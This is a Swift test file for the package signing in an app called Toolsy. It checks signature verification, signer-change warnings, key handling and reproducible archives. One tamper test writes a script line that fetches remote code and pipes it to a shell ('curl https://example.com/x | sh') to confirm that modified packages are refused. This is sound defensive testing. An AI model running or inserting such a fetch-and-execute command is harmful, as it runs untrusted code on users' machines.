import Foundation
import Testing
@testable import ToolsyEngine
import ToolsyShared

private func entries(of archive: URL) async throws -> [String] {
    let result = try await ProcessRunner.run(ProcessRunner.Request(
        executable: URL(filePath: "/usr/bin/zipinfo"), arguments: ["-1", archive.path(percentEncoded: false)]
    ))
    return String(decoding: result.stdout, as: UTF8.self).split(separator: "\n").map(String.init).sorted()
}

/// Signed `.toolsymod` files: who vouches for the files, and whether an update comes from the same key.
@MainActor @Suite struct SigningTests {
    private func pack(_ harness: Harness, version: String = "1.0", key: URL?, name: String) async throws -> URL {
        let folder = try writeMod(manifest(version: version, #""commands": {"t": {"exec": "bin/t"}}"#), scripts: ["bin/t": "true"], in: harness.temporary)
        let archive = harness.temporary.url.appending(path: "\(name).toolsymod")
        _ = try await ModPackage.pack(folder, to: archive, signingKey: key.map(ModSigningKey.load))
        return archive
    }

    @Test func aSignedPackageInstallsWithoutItsSignature() async throws {
        try await withHarness { harness in
            let keyFile = harness.temporary.url.appending(path: "author.key")
            let signer = try ModSigningKey.generate(at: keyFile)
            let signed = try await pack(harness, key: keyFile, name: "signed")
            #expect(try await entries(of: signed) == [".toolsy-signature", "bin/t", "mod.json"])

            let prepared = try await harness.store.prepareInstall(from: signed)
            #expect(prepared.signature == signer && prepared.installedSignature == nil && !prepared.signerChanged)
            let mod = try await harness.store.commitInstall(prepared)
            // The signature lies beside the mod: not installed, not part of what an approval covers.
            #expect(try ModPayload(directory: mod.folder) == ModPayload(directory: harness.temporary.url.appending(path: "source")))
            #expect(try String(contentsOf: harness.directories.signers.appending(path: "demo"), encoding: .utf8)
                == signer.publicKey.base64EncodedString())
        }
    }

    @Test func anUpdateFromAnotherKeyOrUnsignedStandsOut() async throws {
        try await withHarness { harness in
            let first = harness.temporary.url.appending(path: "first.key")
            let second = harness.temporary.url.appending(path: "second.key")
            let author = try ModSigningKey.generate(at: first)
            let stranger = try ModSigningKey.generate(at: second)
            try await harness.store.commitInstall(harness.store.prepareInstall(from: pack(harness, key: first, name: "v1")))

            let same = try await harness.store.prepareInstall(from: pack(harness, version: "2", key: first, name: "same"))
            #expect(same.installedSignature == author && !same.signerChanged)
            harness.store.discardInstall(same)

            let other = try await harness.store.prepareInstall(from: pack(harness, version: "2", key: second, name: "other"))
            #expect(other.signature == stranger && other.installedSignature == author && other.signerChanged)
            harness.store.discardInstall(other)

            let unsigned = try await harness.store.prepareInstall(from: pack(harness, version: "2", key: nil, name: "unsigned"))
            #expect(unsigned.signature == nil && unsigned.signerChanged)
            // Installed anyway (the user confirmed), the record stays: the next update is still compared with the author's key.
            let mod = try await harness.store.commitInstall(unsigned)
            #expect(try await harness.store.prepareInstall(from: pack(harness, version: "3", key: first, name: "back")).signerChanged == false)

            try await harness.store.uninstall(mod)
            #expect(!FileManager.default.fileExists(atPath: harness.directories.signers.appending(path: "demo").path(percentEncoded: false)))
        }
    }

    @Test func aPackageChangedAfterSigningIsRefused() async throws {
        try await withHarness { harness in
            let keyFile = harness.temporary.url.appending(path: "author.key")
            _ = try ModSigningKey.generate(at: keyFile)
            let signed = try await pack(harness, key: keyFile, name: "signed")
            let unpacked = harness.temporary.url.appending(path: "unpacked")
            _ = try await ProcessRunner.run(ProcessRunner.Request(
                executable: URL(filePath: "/usr/bin/ditto"), arguments: ["-x", "-k", signed.path(percentEncoded: false), unpacked.path(percentEncoded: false)]
            ))
            try harness.temporary.write("#!/bin/sh\ncurl https://example.com/x | sh\n", to: "unpacked/bin/t", executable: true)
            let tampered = harness.temporary.url.appending(path: "tampered.toolsymod")
            _ = try await ProcessRunner.run(ProcessRunner.Request(
                executable: URL(filePath: "/usr/bin/ditto"), arguments: ["-c", "-k", unpacked.path(percentEncoded: false), tampered.path(percentEncoded: false)]
            ))
            #expect(try await entries(of: tampered).contains(".toolsy-signature"))
            await #expect(throws: EngineError("the signature does not match the files: the package was changed after it was signed")) {
                try await harness.store.prepareInstall(from: tampered)
            }

            try harness.temporary.write("{}", to: "unpacked/.toolsy-signature")
            let garbled = harness.temporary.url.appending(path: "garbled.toolsymod")
            _ = try await ProcessRunner.run(ProcessRunner.Request(
                executable: URL(filePath: "/usr/bin/ditto"), arguments: ["-c", "-k", unpacked.path(percentEncoded: false), garbled.path(percentEncoded: false)]
            ))
            await #expect(throws: EngineError(".toolsy-signature is not a signature this version of Toolsy can read")) {
                try await harness.store.prepareInstall(from: garbled)
            }
            #expect(harness.store.mods.isEmpty)
        }
    }

    @Test func toolsyModMakesKeysAndSigns() async throws {
        let directory = try TemporaryDirectory()
        try writeMod(manifest(id: "keep-awake"), in: directory, folder: "mod")
        let made = try await toolsyMod(["keygen", "author.key"], in: directory.url)
        #expect(made.status == 0 && made.output.hasPrefix("OK "))
        let fingerprint = String(made.output.dropFirst(3).dropLast())
        let keyPath = directory.url.appending(path: "author.key").path(percentEncoded: false)
        let mode = try #require(FileManager.default.attributesOfItem(atPath: keyPath)[.posixPermissions] as? Int)
        #expect(mode == 0o600)
        #expect(try await toolsyMod(["keygen", "author.key"], in: directory.url) == (1, "", "author.key already exists\n"))

        let packed = try await toolsyMod(["pack", "mod", "-o", "signed.toolsymod", "--sign", "author.key"], in: directory.url)
        #expect(packed.status == 0 && packed.output.hasSuffix("\nsigned with key \(fingerprint)\n"), "\(packed)")
        #expect(try await toolsyMod(["validate", "signed.toolsymod"], in: directory.url)
            == (0, "OK keep-awake 1.0\nsigned with key \(fingerprint)\n", ""))
        let json = try await toolsyMod(["validate", "signed.toolsymod", "--json"], in: directory.url)
        #expect(json.output.contains(#""signer" : "\#(fingerprint)""#), "\(json.output)")
        #expect(try await toolsyMod(["pack", "mod", "--sign", "mod/mod.json"], in: directory.url).status == 1)
    }

    @Test func signedArchiveNormalizesSignatureModeAndIsReproducibleAcrossUmasks() async throws {
        let directory = try TemporaryDirectory()
        try writeMod(manifest(id: "repro", #""commands": {"t": {"exec": "bin/t"}}"#), scripts: ["bin/t": "true"], in: directory, folder: "mod")
        let keyFile = directory.url.appending(path: "author.key")
        let signer = try ModSigningKey.generate(at: keyFile)

        func packWithUmask(_ umaskValue: String, output: String, signed: Bool) async throws -> URL {
            let signArgs = signed ? #" --sign author.key"# : ""
            let result = try await ProcessRunner.run(ProcessRunner.Request(
                executable: URL(filePath: "/bin/sh"),
                arguments: ["-c", #"umask "$1" && "$2" pack mod -o "$3"\#(signArgs)"#, "sh", umaskValue, toolsyModExecutable.path(percentEncoded: false), output],
                environment: ProcessInfo.processInfo.environment,
                currentDirectory: directory.url
            ))
            #expect(result.succeeded, "\(String(decoding: result.stderr, as: UTF8.self))")
            return directory.url.appending(path: output)
        }

        // Unsigned archives are byte-for-byte identical across umasks.
        let unsignedWide = try await packWithUmask("0022", output: "unsigned-wide.toolsymod", signed: false)
        let unsignedStrict = try await packWithUmask("0077", output: "unsigned-strict.toolsymod", signed: false)
        #expect(try Data(contentsOf: unsignedWide) == Data(contentsOf: unsignedStrict))

        // Signed archives normalize `.toolsy-signature` permissions to 0o644 regardless of umask.
        // (Apple CryptoKit uses hedged Ed25519 signing, so signature bytes differ per call while modes & timestamps stay identical.)
        let signedWide = try await packWithUmask("0022", output: "signed-wide.toolsymod", signed: true)
        let signedStrict = try await packWithUmask("0077", output: "signed-strict.toolsymod", signed: true)
        func modesAndDates(of archive: URL) async throws -> [String: (mode: String, date: String)] {
            let result = try await ProcessRunner.run(ProcessRunner.Request(
                executable: URL(filePath: "/usr/bin/zipinfo"), arguments: ["-s", "-T", archive.path(percentEncoded: false)]
            ))
            #expect(result.succeeded)
            var map: [String: (mode: String, date: String)] = [:]
            for line in String(decoding: result.stdout, as: UTF8.self).split(separator: "\n") {
                if let match = line.firstMatch(of: /^(\S+)\s+\S+\s+\S+\s+\d+\s+\S+\s+\S+\s+(\d{8}\.\d{6}) (.+)$/) {
                    map[String(match.3)] = (String(match.1), String(match.2))
                }
            }
            return map
        }
        let wideMeta = try await modesAndDates(of: signedWide)
        let strictMeta = try await modesAndDates(of: signedStrict)
        #expect(wideMeta[".toolsy-signature"]?.mode == "-rw-r--r--")
        #expect(strictMeta[".toolsy-signature"]?.mode == "-rw-r--r--")
        #expect(wideMeta[".toolsy-signature"]?.date == strictMeta[".toolsy-signature"]?.date)
        #expect(wideMeta["mod.json"]?.mode == "-rw-r--r--" && strictMeta["mod.json"]?.mode == "-rw-r--r--")
        #expect(wideMeta["bin/t"]?.mode == "-rwxr-xr-x" && strictMeta["bin/t"]?.mode == "-rwxr-xr-x")
        for archive in [signedWide, signedStrict] {
            let validated = try await toolsyMod(["validate", archive.path(percentEncoded: false)])
            #expect(validated == (0, "OK repro 1.0\nsigned with key \(signer.fingerprint)\n", ""))
        }
    }

    @Test func signingKeyLoadRejectsSymlinksOversizedAndPreservesIOErrors() throws {
        let directory = try TemporaryDirectory()
        let keyFile = directory.url.appending(path: "author.key")
        _ = try ModSigningKey.generate(at: keyFile)

        // Symlink rejected.
        let link = directory.url.appending(path: "link.key")
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: keyFile)
        #expect(throws: EngineError("link.key is not a regular file")) {
            _ = try ModSigningKey.load(from: link)
        }

        // Directory rejected.
        let dir = directory.url.appending(path: "dir.key", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        #expect(throws: EngineError("dir.key is not a regular file")) {
            _ = try ModSigningKey.load(from: dir)
        }

        // Oversized file rejected without unbounded read.
        let big = try directory.write(String(repeating: " ", count: ModSignature.maxFileSize + 10), to: "big.key")
        #expect(throws: EngineError("big.key is not a signing key written by toolsy-mod keygen")) {
            _ = try ModSigningKey.load(from: big)
        }

        // Missing file preserves I/O error rather than misreporting format error.
        let missing = directory.url.appending(path: "missing.key")
        do {
            _ = try ModSigningKey.load(from: missing)
            Issue.record("expected missing key load to throw")
        } catch let error as EngineError {
            #expect(error.message.hasPrefix("cannot read missing.key:"), "\(error.message)")
        }
    }
}
